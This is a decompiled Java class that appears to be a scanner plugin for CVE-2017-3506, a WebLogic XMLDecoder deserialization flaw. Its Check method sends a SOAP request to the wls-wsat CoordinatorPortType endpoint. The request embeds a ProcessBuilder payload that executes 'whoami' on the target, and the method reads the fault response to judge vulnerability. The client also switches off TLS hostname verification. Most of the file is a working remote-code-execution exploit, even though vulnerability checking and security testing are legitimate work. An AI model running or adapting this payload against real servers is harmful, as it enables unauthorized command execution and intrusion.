/*
 * Decompiled with CFR 0.152.
 */
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class CVE_2017_3506 {
    private String name = "xmldecoder\u53cd\u5e8f\u5217\u5316\u6f0f\u6d1e(CVE-2017-3506)";
    private String descript = "Weblogic\u7684WLS Security\u7ec4\u4ef6\u5bf9\u5916\u63d0\u4f9bwebservice\u670d\u52a1\uff0c\u5176\u4e2d\u4f7f\u7528\u4e86XMLDecoder\u6765\u89e3\u6790\u7528\u6237\u4f20\u5165\u7684XML\u6570\u636e\uff0c\u5728\u89e3\u6790\u7684\u8fc7\u7a0b\u4e2d\u51fa\u73b0\u53cd\u5e8f\u5217\u5316\u6f0f\u6d1e\u3002";
    private String code = "CVE-2017-3506";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(120L, TimeUnit.SECONDS).readTimeout(120L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).writeTimeout(120L, TimeUnit.SECONDS).build();

    public String Check(String target) throws IOException {
        Object in = null;
        String payloadUrl = target + "wls-wsat/CoordinatorPortType";
        String content = "<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\">\n<soapenv:Header>\n<work:WorkContext xmlns:work=\"http://bea.com/2004/06/soap/workarea/\">\n<java>\n<object class=\"java.lang.ProcessBuilder\">\n<array class=\"java.lang.String\" length=\"3\">\n<void index=\"0\"><string>whoami</string></void>\n</array>\n<void method=\"start\"/>\n</object>\n</java>\n</work:WorkContext>\n</soapenv:Header>\n<soapenv:Body/>\n</soapenv:Envelope>\n";
        MediaType JSON = MediaType.parse((String)"text/xml' charset=utf-8");
        RequestBody body = RequestBody.create((MediaType)JSON, (String)content);
        Request.Builder requestBuilder = new Request.Builder().url(payloadUrl);
        requestBuilder.addHeader("Content-Type", "text/xml");
        Request request = requestBuilder.post(body).build();
        try {
            Response response = this.okHttpClient.newCall(request).execute();
            String resBody = response.body().string();
            if (resBody.contains("<faultstring>java.lang.ProcessBuilder") || resBody.contains("<faultstring>0")) {
                return "\u5b58\u5728" + this.name;
            }
            return "\u672a\u53d1\u73b0" + this.name;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        return com.artplugin.XmlVerify.verify(target, callbackDomain, this.name, new String[]{"wls-wsat/CoordinatorPortType"});
    }

    public static void main(String[] args) throws IOException {
        CVE_2017_3506 c = new CVE_2017_3506();
        System.out.println(c.Check("http://127.0.0.1:7001/"));
    }
}

